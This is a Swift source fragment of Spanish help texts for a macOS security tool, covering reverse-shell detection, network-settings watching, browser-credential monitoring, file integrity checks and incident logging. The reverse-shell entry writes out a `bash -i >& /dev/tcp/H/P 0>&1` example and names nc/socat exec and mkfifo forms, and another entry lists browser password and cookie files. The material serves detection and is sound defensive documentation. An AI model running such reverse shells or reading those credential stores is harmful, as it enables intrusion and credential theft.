                • Qué detecta: (1) una shell o intérprete (sh, bash, zsh, python, perl, ruby, php, node y similares) cuya entrada (fd 0) y salida (fd 1) son la misma conexión TCP saliente establecida (`bash -i >& /dev/tcp/H/P 0>&1`, o una línea de Python que toma un socket con dup2). (2) nc, ncat o socat que conectan un programa a la conexión con `-e`, `--exec` o `exec:`. (3) un nc junto a una shell iniciada por el mismo proceso padre cuya entrada y salida son tuberías (el bucle con `mkfifo`; el nc que trae el Mac no tiene `-e`, por eso se usa esta forma).
                • Qué destinos vigila: por defecto solo direcciones públicas. La red local doméstica, Tailscale (100.64.0.0/10) y los contenedores no se vigilan, para que el desarrollo remoto y ProxyCommand no den falsas alarmas. La opción de menú «Detección de shell inversa: incluir los pares de la red local» (o `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ReverseShellWatch.IncludePrivateV1 -bool true`) los añade; el loopback nunca se vigila.
                • Qué cuenta como saliente: una conexión aceptada en un puerto de escucha, o con puerto local inferior a 49152, no se trata como shell inversa.
                • Cuándo avisa: solo si ve el mismo estado en dos análisis seguidos, una vez por proceso. El mismo nombre de programa hacia el mismo destino se avisa como máximo una vez cada 15 minutos.
                • Solo aviso: nunca termina el proceso ni corta la red por sí mismo.
                • Límites: la app lee los procesos del usuario con sesión iniciada y el asistente root lee los de otras cuentas, root incluido. No se consulta a un asistente más antiguo que la app, y entonces un proceso de root no se ve. No se vigilan los programas con un nombre fuera de la lista, ni las conexiones a direcciones privadas mientras esa opción de menú esté desactivada. Una shell inversa solo escrita en un archivo de script no se ve hasta que se conecta.
                • Lista de permitidos: para un programa que reconozca, use «Añadir la última detección de shell inversa a la lista de permitidos…» para añadirlo como «nombre@destino».
                • La regla `exec.reverse_shell_argv` del registrador de ejecución de procesos (feat_exec_recorder) detecta al iniciarse la forma escrita en una línea de comandos. Esta función detecta el estado real una vez conectada.
                • Se desactiva automáticamente si se pierde la licencia Pro.
                """,
                recommendation: "Cuando avise, compruebe la ruta del programa y su proceso padre. Si no lo reconoce, termine el proceso y desconecte la red antes de investigar."
            ),
            LocalizedEntry(
                id: "feat_network_settings_watch",
                title: "Supervisión de cambios en los ajustes de red (DHCP falso y WPAD, Pro)",
                summary: "Compara los servidores DNS, el router y la configuración automática de proxy (PAC) que reparte la red conectada con lo que esa misma red dio antes, y avisa de cualquier diferencia. Es una pista de un servidor DHCP falso o de un ataque de intermediario con WPAD. Solo Pro, activada por defecto.",
                details: """
                • Cómo abrirlo: actívelo o desactívelo con el elemento de la barra de menús «🌐/✅ Vigilar cambios en los ajustes de red (Pro)».
                • Cómo funciona: recibe los cambios del almacén de configuración del sistema de macOS (SCDynamicStore), espera unos segundos y lee el DNS y el router de las interfaces cableada y Wi-Fi (en). No usa comandos externos ni tráfico de red.
                • Con qué compara: una red se distingue por su nombre Wi-Fi (SSID) o, si no se puede leer el nombre y en redes cableadas, por la dirección de hardware del router. Una red vista por primera vez solo se aprende, sin aviso.
                • Cambios que avisa: (1) un servidor DNS nunca visto en esa red (se excluyen la dirección del propio router, los resolvedores públicos conocidos y el DNS seguro de RoamSwitch). (2) un router nunca visto y un servidor DNS nunca visto que aparecen juntos, que es lo que reparte un servidor DHCP falso y el aviso recomienda dejar de usar la red si no reconoce el cambio. (3) una configuración automática de proxy (PAC) de un host nunca visto. (4) la «detección automática de proxy» (WPAD) recién activada. Si el propio router es nuevo y además reparte su propia dirección como servidor DNS, se muestra el mismo aviso (router nuevo más servidor DNS nuevo); la dirección del router solo se excluye cuando el router ya es conocido.
                • Qué ignora: un router que cambia solo se recuerda nada más (el cambio es habitual, y los cambios de puerta de enlace los cubren el historial de redes y la vigilancia ARP). No se leen las VPN, Tailscale ni otros túneles (utun, etc.). El DNS guardado en los ajustes de un servicio (por usted, un perfil de configuración o el DNS seguro de RoamSwitch) no viene de la red y no se compara con el historial de la red (el punto siguiente lo cubre). Un perfil DNS-over-HTTPS no aparece aquí. En una red que ha mostrado tres o más routers (campus u oficina con una subred por lugar), un router nuevo se considera normal.
                • DNS guardado: un servidor DNS nuevo en los ajustes guardados de un servicio cableado o Wi-Fi (escrito con `networksetup -setdnsservers` o en el panel Red de Ajustes del Sistema) se notifica una vez, como aviso débil. Se excluyen la propia dirección del router, el loopback, los resolvedores públicos conocidos, el DNS seguro de RoamSwitch y todo lo que ese servicio ya tenía guardado. No se puede saber quién escribió el ajuste guardado, así que un cambio hecho por ti se ve igual; acéptalo desde el menú para registrarlo como conocido. La primera lectura tras iniciarse la vigilancia y un servicio visto por primera vez solo se aprenden. Los servicios de túneles (utun, etc.) no se leen.
                • Aceptar: el mismo aviso se envía una sola vez. Para un cambio cuyo motivo conoce, como cambiar el router, elija en el menú «Actualizar la referencia de los ajustes de red al estado actual…» y se registrará el estado presente como el propio de esa red. Nunca acepta por sí mismo.
                • Relación con la auditoría: el elemento «Detección automática de proxy (WPAD / PAC)» (proxy_autodiscovery) comprueba si WPAD o un PAC aportado por la red está en vigor ahora mismo.
                • Solo aviso: no cambia ningún ajuste ni bloquea nada.
                • Límites: un servidor DHCP falso en sí no se ve; solo la diferencia en su resultado es una pista. No se detecta un servidor falso que reparta el mismo DNS y router que antes. macOS no tiene LLMNR. El servicio de nombres NetBIOS (netbiosd) existe en macOS, pero no se vigila la manipulación de sus respuestas. mDNS (Bonjour) es una función que trabaja como se diseñó y no se trata como hallazgo.
                • Se desactiva automáticamente si se pierde la licencia Pro.
                """,
                recommendation: "Cuando avise, compruebe el nombre de la red y los servidores DNS o el router mostrados. Si cambió de router o de proveedor, acéptelo; si no lo reconoce, deje de usar esa red."
            ),
            LocalizedEntry(
                id: "feat_browser_credential_watch",
                title: "Supervisión de acceso a credenciales del navegador (Pro, desactivada por defecto)",
                summary: "Avisa cuando un programa distinto del navegador lee el archivo en el que un navegador guarda sus contraseñas o cookies. Solo Pro, desactivada por defecto, solo aviso. Los programas que usted reconoce, como uno de copias de seguridad, se pueden exceptuar.",
                details: """
                • Cómo abrirla: elemento de menú «Supervisión de acceso a credenciales del navegador (Pro)». Está desactivada por defecto, incluso con Pro. Sabe quién abrió el archivo por la extensión Endpoint Security; sin la extensión vigila los archivos por sí misma y busca el programa después con lsof, lo que puede no llegar a nombrarlo.
                • Qué vigila: los archivos de contraseñas y cookies guardadas de Chrome, Brave, Edge, Vivaldi, Chromium, Arc, Opera y Opera GX (Login Data, Cookies), de Firefox (logins.json, key4.db, cookies.sqlite) y Cookies.binarycookies de Safari solo cuando macOS deja que RoamSwitch lea esa carpeta. No avisa de una lectura del propio navegador.
                • El aviso: nombra el almacén, el programa (ruta completa y PID), su proceso padre y su comando. La lectura de un programa desconocido puede ser malware que roba credenciales (MITRE T1539). Solo aviso: nunca corta la red.
                • Excepciones (Pro): un programa de copias de seguridad como rsync, restic o Carbon Copy Cloner lee estos archivos por diseño. Use el botón del aviso, o escriba una entrada en el elemento de menú «Avisos de credenciales del navegador detenidos…». Una entrada es un ID de equipo de firma (todos los programas de ese desarrollador; la firma debe ser válida) o una ruta de programa (exactamente esa ruta; otro archivo que se ponga después en la misma ruta también coincide, porque una ruta no lleva firma). Una entrada no caduca; la lista admite hasta 64 entradas y los botones de los avisos se pueden usar 20 veces al día. «Reanudar todos los avisos detenidos» en la ventana vacía la lista.
                • Sin botón para herramientas generales: el aviso sobre un shell, un intérprete o una herramienta de red como sh, python o curl no tiene botón, porque exceptuarlo ocultaría todos los scripts que se ejecuten con él. Una entrada así solo se añade escribiéndola en la ventana.
                • Qué hace un acceso exceptuado: no hay banner ni entrada en el historial de avisos. Se anota como información («exceptuado por la persona») en el registro de actividad de seguridad (`get_incident_timeline`, source browserCredentialWatch) y no aparece en `recentEvents` de `get_browser_credential_watch_status`. La supervisión sigue activa y cuenta como activa.
                • MCP: la entrada `browserCredentialWatchGuard` de `get_guard_status` incluye `userExclusionCount` y `userExclusions` (kind, value, developerName, addedAt, source), solo lectura. Por MCP no se puede añadir ninguna excepción. `source` indica cómo se añadió la entrada (un botón del aviso o escrita a mano); las entradas guardadas por una versión anterior no lo tienen.
                """,
                recommendation: "Si no configuró usted el programa, trate el aviso como real: averigüe de dónde viene el programa, ciérrelo y cambie las contraseñas guardadas en ese navegador. Exceptúe solo programas que instaló a propósito, como una herramienta de copias de seguridad."
            ),
        ]
    }

    // MARK: - Features: audit, monitoring & platform

    private static func featuresEsAudit() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_critical_path_fim",
                title: "Supervisión de manipulación de archivos críticos del sistema (Critical Path FIM) (Pro)",
                summary: "Registra una línea base SHA-256 de archivos críticos como sudoers, la configuración SSH, PAM y hosts, que las actualizaciones legítimas del sistema o las instalaciones de apps casi nunca cambian, y te avisa de cualquier modificación, eliminación o archivo nuevo.",
                details: """
                • Archivos: `/etc/sudoers`, todo lo que hay bajo `/etc/sudoers.d/`, todo lo que hay bajo `/etc/pam.d/`, `/etc/ssh/sshd_config`, todo lo que hay bajo `/etc/ssh/sshd_config.d/`, `/etc/hosts`, y `~/.ssh/authorized_keys` de root. Son de solo acceso para root, así que el asistente privilegiado calcula los hashes.
                • Cuándo: los FSEvents en `/etc`, `/etc/pam.d` y `/etc/ssh` provocan un nuevo análisis casi en tiempo real, con un análisis cada hora como respaldo.
                • Línea base: se captura en el primer análisis. Un cambio o una eliminación detectados nunca se adoptan automáticamente como nueva línea base, así que el hallazgo persiste hasta que una persona lo revise; el mismo estado no se vuelve a notificar y cualquier cambio posterior sí. Un archivo nuevo o eliminado bajo `/etc/ssh/sshd_config.d/` se notifica una vez y luego se refleja en la línea base. sudoers, sudoers.d, PAM (`/etc/pam.d/`) y el authorized_keys de root son detecciones protegidas: nada se incorpora automáticamente, ni archivos nuevos ni eliminados, y ni el filtro de notificaciones repetidas ni una ventana de mantenimiento retienen sus alertas (feat_automation_safety). `/etc/pam.d/sudo_local`, que se crea al activar Touch ID para sudo, se notifica una vez y sigue como hallazgo hasta que se acepte. Cuando un archivo PAM cambia después de una actualización de macOS, la alerta lo indica. Para aceptarlos: Protección contra malware → «Actualizar la referencia de los archivos críticos al estado actual…», que muestra antes la lista de diferencias.
                • Aviso de punto ciego: si no se puede contactar con el asistente durante 3 análisis seguidos, se te avisa de que la detección de manipulación no está funcionando.
                • Nota: mientras la Protección de enlaces funciona en su alternativa mediante hosts, RoamSwitch puede reescribir por sí mismo su sección gestionada de `/etc/hosts`. Los LaunchAgents / Daemons los cubre feat_persistence_monitor_guard.
                • Predeterminado: se activa automáticamente al activar Pro por primera vez. Menú: Protección contra malware → «Supervisar periódicamente archivos críticos del sistema en busca de manipulaciones (Pro)».
                • Pista SSH: la notificación añade las sesiones SSH iniciadas en el mismo periodo (desde 30 minutos antes del cambio): origen, cuenta, método de autenticación y si la sesión sigue abierta. Es solo una pista basada en la coincidencia de horas y no indica si esa sesión modificó el archivo (este Mac no registra qué proceso escribió en él). Si no se encontró ningún inicio de sesión SSH, lo indica.
                """,
                recommendation: "Cuando recibas un aviso, comprueba si hiciste tú mismo el cambio (por ejemplo `sudo visudo` o una edición de configuración). Si no, examina el archivo de inmediato y plantéate cambiar tu contraseña."
            ),
            LocalizedEntry(
                id: "feat_security_log_audit",
                title: "Auditoría de registros de seguridad Mac (manual, detección de anomalías de plantilla, copia para consulta con IA)",
                summary: "Extrae del registro unificado de macOS los fallos de sudo, las conexiones SSH, los bloqueos de Gatekeeper, las detecciones de XProtect y los eventos de autenticación, y también lista nuevos patrones de registro y picos de frecuencia (anomalías de plantilla). Disponible en la edición gratuita.",
                details: """
                • Abrir: «Auditoría de seguridad Mac» → «📜 Auditoría de registros de seguridad Mac…», o la herramienta MCP `audit_security_logs`.
                • Periodo: últimas 24 horas, 3 días o 7 días.
                • Tarjetas resumen: fallos de Sudo, conexiones SSH, bloqueos de Gatekeeper, detecciones de XProtect, anomalías de plantilla. Se puede filtrar por categoría y buscar.
                • Anomalías de plantilla: las líneas de registro se convierten en plantillas enmascarando las partes variables (direcciones IP, direcciones hexadecimales, números). Saca a la luz patrones nunca vistos en este Mac ([nuevo]) y picos muy por encima de su frecuencia habitual ([pico z=…], puntuación z de 3 o más). La frecuencia de cada patrón se aprende tras 3 observaciones, tras lo cual un volumen normal deja de alertar.
                • Veredicto en lenguaje llano: un asistente basado en reglas en el dispositivo resume el resultado para no expertos con puntos concretos que comprobar (sin API externa).
                • Salida: «Copiar informe», «Copiar materiales para consulta con IA» (copia una pregunta más los registros para pegar en Claude, ChatGPT y similares; RoamSwitch no envía nada), y «Exportar CSV (Pro)».
                """,
                recommendation: "Ejecútala cuando sigan llegando notificaciones sospechosas o el Mac se comporte de forma extraña, y comprueba si hay detecciones de XProtect o un aumento de fallos de sudo."
            ),
            LocalizedEntry(
                id: "feat_scheduled_log_audit",
                title: "Auditoría periódica de registros (Pro)",
                summary: "Ejecuta la auditoría de registros en segundo plano cada hora. Solo notifica las líneas cuyo tipo y siguiente paso son claros, como fallos de autenticación y cambios de permisos. Las anomalías estadísticas cuyo tipo no se puede determinar no se notifican; se registran en el historial de notificaciones.",
                details: """
                • Frecuencia: cada hora, analizando la última hora. El primer análisis se hace unos 10 segundos después de activarla; como incluye los registros de arranque de la propia app, solo aprende y no notifica.
                • Tipos que se notifican: rechazos de sudo (contraseña incorrecta, etc.), inicios de sesión SSH fallidos y correctos, fallos de autenticación de administrador, restablecimientos de permisos de privacidad, bloqueos de Gatekeeper, avisos del kernel (panic, watchdog), errores de disco y del sistema de archivos y cierres inesperados repetidos de una app (3 o más veces en un análisis). La gravedad está fijada por tipo y no depende del tamaño de una estadística.
                • Notificación: la conclusión, qué hacer y la causa, y después el programa y su firma, cuándo apareció por primera vez, la frecuencia anterior de ese tipo y el comando `log show` que muestra las líneas.
                • Solo en el historial de notificaciones: las ejecuciones con derechos de administrador (por ejemplo una autenticación de administrador correcta). Los patrones nuevos y los picos de frecuencia cuyo tipo no se puede determinar se registran como un solo elemento, «Auditoría de registros: patrones nuevos sin clasificar: N», sin notificación.
                • Compartido con la auditoría manual: usa el mismo análisis y la misma base aprendida que la «Auditoría de registros de seguridad Mac» manual y la herramienta MCP `audit_security_logs`. Mientras la auditoría periódica de registros está en marcha (activada y con Pro activo), una auditoría por MCP solo examina y responde: no cambia la base aprendida ni el historial de notificaciones, así que la siguiente auditoría periódica le avisa igualmente de lo que MCP encontró primero.
                • Valor por defecto: se activa automáticamente la primera vez que se activa Pro. Menú: Protección contra malware → «Auditoría periódica de registros (Pro)».
                """,
                recommendation: "Cuando llegue una notificación, pegue en Terminal el comando de su línea «Comprobar» para ver las líneas. Si fue una acción suya (su propio sudo, su propio fallo de inicio de sesión), no hay que hacer nada."
            ),
            LocalizedEntry(
                id: "feat_containment_incident_timeline",
                title: "Cronología de incidentes de contención (registro unificado, correspondencia con MITRE ATT&CK)",
                summary: "Guarda las cuatro respuestas automáticas (suplantación ARP, archivos señuelo de ransomware, corte vinculado a XProtect, bloqueo automático de puerto desconocido) en un registro cronológico único en el dispositivo, para que después puedas revisar qué pasó, qué se hizo y cuándo se resolvió.",
                details: """
                • Registrado: hora, origen, gravedad, resumen, nombre del proceso y PID (si se conoce), acción tomada, y hora y motivo de la resolución (liberado manualmente, liberado automáticamente por tiempo de espera, o añadido a la lista de permitidos).
                • MITRE ATT&CK: solo se añade un identificador de técnica cuando la correspondencia es segura (suplantación ARP = T1557; archivo señuelo eliminado o renombrado = T1485; cifrado = T1486; otra manipulación = T1565). Nada se adivina.
                • Almacenamiento: `~/Library/Application Support/RoamSwitch/containment_incident_timeline.json` (los 200 más recientes). Nunca se envía a ningún sitio.
                • La herramienta MCP `get_incident_timeline` devuelve esta cronología unificada (útil para triaje con una IA local durante un Air-Gap). El historial por protección también está disponible mediante `get_canary_status`, `get_port_anomaly_incidents` y `get_runtime_threat_status`.
                • Cuando se guarda un paquete de pruebas, el guardado se añade como registro bajo el de la detección, y el registro de la detección recibe el nombre del paquete y el SHA-256 de su manifiesto. El vínculo solo se crea si se conoce el id del registro que lo originó, nunca por la mera cercanía en el tiempo. `get_incident_timeline` añade parentEventID, rootEventID y evidenceRefs solo donde existen. `get_incident_timeline` también comprueba cada paquete que nombra evidenceRefs con la cadena de anclaje tal como está ahora y devuelve el resultado en evidenceChecks (matches, bundle_missing, manifest_altered, ref_changed, chain_broken, not_anchored, unchecked); stale es true cuando la referencia ya no coincide con la cadena.
                • Cuando no se puede leer el archivo de registro (dañado o sin permiso), se indica como ilegible en lugar de una lista vacía (ventana del registro de actividad; recordFile es unreadable en `get_incident_timeline`). Un archivo dañado se aparta como .bak antes de escribir el siguiente registro (ni se sobrescribe ni se borra).
                • Cadena de registros: cada registro lleva el hash del anterior (prevHash, SHA-256). Si una parte de los registros se modificó o se eliminó y la cadena no cuadra, la ventana del registro de actividad muestra una franja, y `get_incident_timeline` lo indica en chain y chainBreak. Es solo un aviso: se siguen mostrando todos los registros legibles. No hay clave, así que una reescritura del archivo entero no se distingue.
                • Entrada perdida: cuando la entrada del guardián que creó un registro se perdió entre 5 minutos antes y 1 minuto después (o está perdida ahora), el registro recibe blindNear, y el registro de actividad indica que pueden haberse pasado por alto sucesos relacionados.
                • Agrupación: además de los procesos enlazados a la misma causa por el programa que los inició y el mismo proceso, los incidents de `get_incident_timeline` agrupan también los registros sobre la misma dirección remota (origen SSH, origen de un escaneo de puertos, par de una shell inversa; en 60 minutos) y los de la misma sesión SSH (sshSession). La agrupación es una estimación automática, no la prueba de un solo ataque.
                """,
                recommendation: "Después de un corte automático, revisa esta cronología junto con el historial de notificaciones para encontrar la causa y evitar que se repita."
            ),
            LocalizedEntry(
                id: "feat_automation_safety",
                title: "Detecciones protegidas, ventana de mantenimiento, y registro y límites de las respuestas automáticas",
                summary: "Las detecciones que siempre necesitan a una persona (detecciones protegidas) se definen en un solo lugar, y sus alertas nunca se retienen. Cada bloqueo, pausa y aislamiento automático se registra y se confirma con el estado real; lo que supere el alcance fijado de las respuestas automáticas queda solo como recomendación.",
                details: """
                • Detecciones protegidas: la lectura de una credencial señuelo (honeytoken), y los cambios en sudoers y sudoers.d, PAM (`/etc/pam.d/`) y el authorized_keys de root. No les afectan el filtro de notificaciones repetidas, la ventana de mantenimiento ni ninguna incorporación automática a una línea base. Un cambio de PAM tras una actualización de macOS tampoco se incorpora automáticamente; la alerta indica que se encontró después de la actualización. Solo «Actualizar la referencia de los archivos críticos al estado actual…» los incorpora a la línea base.
                • Ventana de mantenimiento: menú → «Recuperación y desinstalación» → «Iniciar una ventana de mantenimiento…». Elija 1, 2 o 4 horas; el motivo es obligatorio. Se necesita la contraseña de un administrador, y el asistente con privilegios la guarda con permisos de root. Mientras dura, las notificaciones que no son detecciones protegidas se guardan en el historial de notificaciones sin aviso ni sonido, y al terminar se muestra un resumen una vez. La detección y las respuestas automáticas siguen funcionando.
                • Registro de las respuestas automáticas: el bloqueo de un origen SSH, el bloqueo de un origen de escaneo de puertos, el Air-Gap, la pausa de un proceso y el bloqueo de una cuenta de servidor web los registra el asistente con privilegios antes y después de ejecutarse (`/Library/Application Support/RoamSwitch/action_journal.jsonl`, solo root puede leerlo y escribirlo). Después de cada uno se vuelven a leer las reglas de pf (`pfctl -sr`) o el estado del proceso, y solo se marca como hecho si está en efecto. Si el asistente se reinició a mitad, el registro se cierra al arrancar según el estado real. Los archivos en cuarentena los registra la app en su propio registro.
                • Recuperación de emergencia de la red: primero se deshacen, de la más reciente a la más antigua, las respuestas de red registradas (Air-Gap, bloqueos de orígenes SSH, bloqueos de orígenes de escaneo); después se restablecen los elementos habituales. Los procesos en pausa y las cuentas bloqueadas se liberan desde sus propias pantallas.
                • Límites de las respuestas automáticas: menú → «Recuperación y desinstalación» → «Límites de las respuestas automáticas…». Defina hasta dónde pueden llegar las respuestas automáticas (nada / hasta bloquear un origen / hasta pausar un proceso / hasta el Air-Gap). Lo que supere eso no se hace, y se notifica «Una respuesta automática pasó a ser una recomendación» (una vez por hora y tipo). Las respuestas hechas a mano no tienen límite. Cambiarlos requiere la contraseña de un administrador.
                • Nada de esto se puede cambiar desde un agente de IA (MCP).
                """,
                recommendation: "Si sabe que unos trabajos o una actualización van a provocar muchas notificaciones, use una ventana de mantenimiento y luego revise el resumen y el historial de notificaciones."
            ),
            LocalizedEntry(
                id: "feat_forensic_evidence_bundles",
                title: "Paquetes de evidencia de incidentes y detección de manipulación",
                summary: "Los paquetes de evidencia que se guardan automáticamente cuando se contiene un ransomware o una amenaza en ejecución se comprueban después, con un registro en cadena guardado fuera de los paquetes, para saber si se alteraron. Es detección de manipulación, no prevención.",
                details: """
                • Guardado: al contener un ransomware o una amenaza en ejecución, la lista de procesos, las conexiones de red, los archivos modificados recientemente en las carpetas vigiladas y (si se identifica) los archivos abiertos del proceso sospechoso se guardan como un paquete en `~/Library/Application Support/RoamSwitch/incident-evidence/`. manifest.json contiene el SHA-256 de cada archivo. No se incluyen una captura de paquetes ni la memoria del proceso. También se guardan las direcciones, los puertos y los estados de los sockets TCP y UDP del proceso sospechoso (`process/network.json`; no lo que se envió por ellos). Excepción: si activa la opción «Captura previa de paquetes» (desactivada por defecto, Pro), se guarda el tráfico de los últimos segundos con cada paquete cortado al final de sus cabeceras (sin contenido; `packet_preroll/`, con el SHA-256 de cada archivo). La captura en sí escribe los primeros 96 bytes de cada paquete (las cabeceras y, si son cortas, un poco del contenido) en una carpeta que solo root puede leer, solo durante un breve periodo reciente.
                • Vínculo: manifest.json incluye el id del registro de detección que originó el guardado (solo si se conoce). En la cronología de incidentes, el registro de detección apunta a este paquete por su nombre.
                • Cadena: el SHA-256 del manifiesto del paquete se escribe, línea a línea y junto con el hash de la línea anterior, en `chain.log`, fuera del paquete (en la misma carpeta incident-evidence, 0600). Una escritura solo se confirma después de volcarla al disco (F_FULLFSYNC).
                • Comprobación: la herramienta MCP de solo lectura `get_forensic_evidence_bundles` devuelve un valor `integrity` para cada paquete: `verified`, `manifest_altered`, `artifact_altered:<nombre>`, `artifact_missing:<nombre>`, `not_anchored` (un paquete creado antes de la cadena, o cuya línea se eliminó) o `chain_broken` (la cadena está rota y su parte legible no tiene ninguna línea de este paquete, así que no se puede comprobar). También devuelve `chainOk` y `chainBrokenAt` para toda la cadena, y `missingBundles` para los paquetes que la cadena menciona y han desaparecido.
                • Marca de inicio y cabecera de la cadena: un registro nuevo empieza con una marca de inicio (una línea para el paquete `@genesis`). En un registro que la tiene, un paquete capturado después de la marca pero sin línea es `anchor_removed` (su línea se cortó del final); un paquete anterior a la marca sigue siendo `not_anchored`. `get_forensic_evidence_bundles` y `get_incident_timeline` devuelven también `chainHead` (`seq` es el número de líneas, `chain` el hash de la última). Guárdelo fuera de este Mac y vuelva a pasarlo después como `witness` (`SEQ:HASH`): `chainWitness` será entonces `consistent`, `truncated` (menos líneas que antes), `diverged` (el hash de esa línea difiere), `invalid` o `chain_broken`. La cabecera de cada línea nueva también se escribe en el registro del sistema (etiqueta `roamswitch-evidence`). Cada manifiesto anota cuánto duró la captura (`durationMs`) y cuándo terminó cada artefacto (`elapsedMs`).
                • Cuando la cadena deja de ser continua: no se añade ninguna línea a ese registro, para no ocultar dónde se rompió. Se conserva con un nombre que empieza por `chain-broken-`, se inicia un registro nuevo y se le avisa una vez. El registro nuevo empieza con el nombre y el SHA-256 del registro conservado. Los registros conservados nunca se eliminan. La causa es que el registro fue modificado o un error de versiones anteriores, que podían guardar dos paquetes a la vez. `get_forensic_evidence_bundles` y `get_incident_timeline` enumeran los registros conservados en `earlierBrokenLogs` (`chainOk` se refiere solo al registro en uso). Un paquete guardado después del punto en que se rompió un registro conservado aparece como `chain_broken`. Si hay demasiados registros conservados, no se inicia uno nuevo: muévalos a otra carpeta como indica la notificación.
                • Límite: es detección de manipulación, no prevención. Quien pueda reescribir a la vez la carpeta y el registro puede construir un historial coherente.
                """,
                recommendation: "Antes de fiarse de un paquete cuyo `integrity` no sea `verified`, compruebe si la carpeta fue modificada. `not_anchored` también aparece en los paquetes creados antes de la cadena."
            ),
            LocalizedEntry(
                id: "feat_security_activity_log",
                title: "Registro de actividad de seguridad (búsqueda, filtros y un gráfico temporal en todos los incidentes)",
                summary: "Unifica la cronología de incidentes de contención y las detecciones confirmadas de malware en archivos adjuntos de correo en una sola pantalla que puedes buscar por palabra clave, filtrar por categoría/gravedad y explorar mediante un gráfico temporal.",
                details: """
                • Cómo abrirlo: menú «Auditoría de seguridad Mac» → «📈 Registro de actividad de seguridad…».
                • Fuentes de datos: la cronología de incidentes de contención (feat_containment_incident_timeline, los 200 más recientes) combinada con las detecciones de malware confirmadas por la protección de descargas de webmail (feat_webmail_download_guard).
                • Filtros: categoría (suplantación ARP, archivo señuelo de ransomware, Air-Gap vinculado a XProtect, anomalía de puerto, ClickFix, registro de ejecución, detección de entropía de ransomware, honeytoken, vigilancia de credenciales del navegador, detección de shell inversa, vigilancia de la configuración de red, descarga peligrosa), gravedad (todas/info/warning/critical), período (últimas 24 horas / últimos 3 días / últimos 7 días / todo el período), y búsqueda de texto libre (coincidencia de subcadena sin distinguir mayúsculas en el resumen, el detalle y el nombre de categoría).
                • Gráfico temporal: gráfico de barras con el número de detecciones en el período seleccionado — barras por hora si el intervalo es de 72 horas o menos, por día si es mayor, cambiando automáticamente. Haz clic en una barra para limitar la lista a esa franja horaria; vuelve a hacer clic para quitar el filtro.
                • Límite de visualización: muestra hasta las 500 entradas más recientes (un mensaje te avisa si hay más y sugiere filtrar).
                • Exportación: exportación a CSV (Pro). En las exportaciones a CSV (historial de notificaciones, auditoría de registros, registro de actividad, análisis de CVE y similares), una celda que empieza por =, +, -, @, un tabulador o un retorno de carro lleva delante un ' para que una hoja de cálculo no la ejecute como fórmula (un paquete npm @scope/pkg también lleva el ').
                • Diferencia con pantallas similares: «Auditoría de registros de seguridad Mac» cubre otra fuente de datos, el propio registro unificado de macOS (sudo, SSH, Gatekeeper, XProtect). «Historial de notificaciones» es el registro de 7 días de cada notificación enviada por RoamSwitch. Esta pantalla es el único lugar para buscar en las propias decisiones de contención de RoamSwitch.
                """,
                recommendation: "Utilízalo para revisar qué ocurrió tras un corte automático, o para comparar tendencias de detección por categoría y período."
            ),
            LocalizedEntry(
                id: "feat_notification_history",
                title: "Historial de notificaciones (última semana)",
                summary: "Guarda cada notificación enviada por RoamSwitch durante 7 días para que puedas revisar los avisos que hayas pasado por alto. Los eventos registrados en el historial sin aviso, como la detección de una firma de prueba EICAR, también aparecen aquí. Disponible en la edición gratuita.",
                details: """
                • Abrir: «Auditoría de seguridad Mac» → «🔔 Historial de notificaciones…».
                • Retención: 7 días; las entradas más antiguas se eliminan automáticamente cada vez que se registra una nueva.
                • Contenido: hora, título y cuerpo, incluidas las alertas de amenaza, los eventos de conexión de la Protección de enlaces, las detecciones de ClickFix y de claves secretas, y los cortes automáticos.
                • Firma de prueba EICAR: el archivo de prueba inofensivo estándar del sector no es una amenaza real, así que no se pone en cuarentena ni se bloquea y no aparece ningún aviso; solo se registra aquí. Esto se aplica igual a la protección de descargas, los análisis rápidos y los análisis programados.
                • Idioma: los títulos y textos se muestran en el idioma que la app tiene ahora, no en el que estaba activo al registrarlos. También se guardan los cambios de nivel de protección y los avisos de reinicio automático del watchdog. Las notificaciones registradas antes de este cambio se quedan en el idioma en que se registraron.
                • Un asistente de IA puede leerlo mediante la herramienta MCP `get_notification_history`.
                • Alertas del mismo tipo: las alertas del mismo tipo que solo difieren en sus valores (un número de puerto, una dirección) muestran banner y sonido una vez cada 10 minutos como máximo. Las retenidas se registran aquí igualmente cada vez. Las detecciones protegidas (feat_automation_safety) y los avisos del estado de aislamiento nunca se retienen por esto.
                """,
                recommendation: "Si te perdiste una notificación mientras estabas fuera u ocupado, compruébala aquí."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_auditor",
                title: "Protección del portapapeles (aviso de pegado de clave API y eliminación de comandos ClickFix)",
                summary: "Vigila el portapapeles solo en el dispositivo, avisa cuando se ha copiado una clave API o una clave privada para que no la pegues por error, y vacía automáticamente el portapapeles cuando copias un comando malicioso que un sitio de estafa quiere que ejecutes (ClickFix). Activada por defecto en la edición gratuita.",
                details: """
                • Supervisión: comprueba los cambios del portapapeles aproximadamente una vez por segundo. El contenido nunca se envía ni se almacena.
                • Claves detectadas: claves API y tokens de OpenAI, Anthropic, GitHub, AWS, Hugging Face, Google AI / Gemini, Slack y Stripe, además de claves privadas RSA / SSH. También frases semilla de monederos cripto (BIP39) y claves privadas de Bitcoin (WIF/BIP32), ambas verificadas por checksum para reducir los falsos positivos.
                • Para claves secretas: solo notificación («Clave confidencial detectada en el portapapeles»); el portapapeles no se vacía, ya que una clave filtrada aún puede revocarse y renovarse después.
                • Para comandos ClickFix: notificación («Comando sospechoso detectado en el portapapeles») y el portapapeles se vacía de inmediato, deteniendo el pegado allá donde fuera a ir: Terminal, Editor de scripts, Spotlight u otro lugar. Esto complementa a feat_clickfix_guard, que vigila el historial del shell.
                """,
                recommendation: "Después de copiar una clave API, ten cuidado de dónde la pegas, sobre todo en chats de IA y formularios web. Si la compartiste por error, revócala y renuévala de inmediato."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_audit_tool",
                title: "Auditoría manual de fugas de secretos / claves API (pegar texto o analizar una carpeta entera)",
                summary: "Una herramienta de auditoría a demanda que comprueba al instante el texto pegado o analiza una carpeta de forma recursiva, mostrando números de línea, valores enmascarados y pasos de revocación para cada tipo de clave. Disponible en la edición gratuita.",
                details: """
                • Abrir: Protección contra malware → «🔑 Auditar manualmente fugas de secretos/claves API…», o la herramienta MCP `audit_secrets` (con `text` o `path`).
                • Método: expresiones regulares más una puntuación de entropía de Shannon. Los valores detectados se muestran enmascarados.
